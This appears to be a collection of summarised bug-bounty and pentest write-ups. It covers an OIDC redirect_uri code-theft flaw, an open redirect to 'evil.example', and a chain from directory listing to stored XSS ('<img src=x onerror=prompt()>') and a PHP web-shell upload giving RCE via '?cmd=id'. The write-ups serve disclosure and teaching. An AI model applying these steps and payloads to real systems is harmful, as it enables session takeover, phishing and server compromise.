**Severity/Bounty:** $1,500

1. Capture the login flow URL: `/en/login?next=/openid/authorize?client_id=&redirect_uri=https://billing.private.com/internal/auth/oidc_callback&response_type=code&...`.
2. Send it to Repeater and change `redirect_uri` to an attacker-controlled host.
3. The server accepts it and redirects the browser (and the OIDC `code`) to the attacker.
4. Exchange/replay the code to access the victim's session — the "restricted actions on the login page" impact.
5. Report the unvalidated redirect_uri in the OpenID flow.
Root cause: The OIDC login flow accepted an arbitrary redirect_uri without an allowlist, so an attacker could redirect the authorization code to their own host and take over the session.

> Source: https://medium.com/@bugbounty_learners/1500-open-reduction-bug-performed-restricted-actions-in-login-page-4194359c1fc2

---

## Open Redirect in the action Parameter of actions.php

**Target:** example.com (web application)

1. Browse the app and note a URL of the form `https://example.com/actions.php?action=<value>`.
2. The `action` parameter decides where the page redirects after the request.
3. Replace the value with an external URL: `actions.php?action=https://evil.example`.
4. The browser is redirected to the attacker's site — usable for phishing from the trusted domain.
5. Report the unvalidated redirect (add a PoC page showing the redirect chain).
Root cause: The `action` parameter was used as a redirect target without an allowlist, so an attacker could craft links that bounce users from the trusted domain to an arbitrary site.

> Source: https://medium.com/@360Security/unmasking-open-redirect-vulnerabilities-a-real-world-discovery-348081e5d03e

---

## Directory listing to PII to passwordless HR dashboard to stored XSS and PHP-upload RCE

**Target:** Corporate HR subdomain (redacted, pentest)

**Severity/Bounty:** Not stated (pentest)

1. Subdomain-enumerate (subfinder, amass, assetfinder, alterx), resolve with httpx, then run `httpx -sc -title` and grep the titles for `Index of /` - a zero-effort directory-listing finder.
2. `hr.redacted.com/uploads` listed employee photos; the parent site also served `/teamlevel`, a hierarchy page with every employee's professional email, personal phone, full name and hobbies.
3. Fuzz the subdomain: `/hrms` asked only for an employee email to log in - no password, no OTP - and accepted any address harvested from `/teamlevel`. Access to a user's dashboard and their editable record followed.
4. In the dashboard, submit `<img src=x onerror=prompt()>` in all four input boxes; the payloads are stored and fire on the public `/teamlevel` profile - four stored XSS with an access-control root cause.
5. Re-login, upload an image, intercept with Burp and change the extension to `.php`. The upload endpoint allowed `php` and had no size limit.
6. The storage path was not disclosed anywhere in the JS or responses, so go back to the `/uploads` directory listing: the uploaded `shell.php` is sitting there. Request it with `?cmd=id` - RCE.
7. Report as one chain: directory listing + PII exposure + passwordless authentication + stored XSS + unrestricted file upload leading to RCE, with each hop's evidence.
Root cause: Multiple independent failures stacked: directory listing exposed employee PII including the email addresses used as the only credential by the HRMS login, the dashboard trusted any known email as authentication, and the upload handler accepted PHP into a directory that was publicly listed and executable.

> Source: https://medium.com/@ar_hawk/how-a-simple-directory-listing-leads-to-pii-data-leakage-remote-code-execution-and-many-more-104b09e644f4
